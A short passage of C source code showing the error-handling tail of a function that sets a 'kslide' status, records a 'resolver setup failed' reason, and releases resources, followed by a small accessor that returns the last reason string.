		status = KSLideStatusNotFound;
	} else {
		snprintf(g_reason, sizeof g_reason, "%s", "resolver setup failed");
		status = KSLideStatusError;
	}
	resolver_release();
	g_log_callback = NULL;
	g_log_context = NULL;
	return status;
}

const char *kslide_last_reason(void)
{
	return g_reason;
}

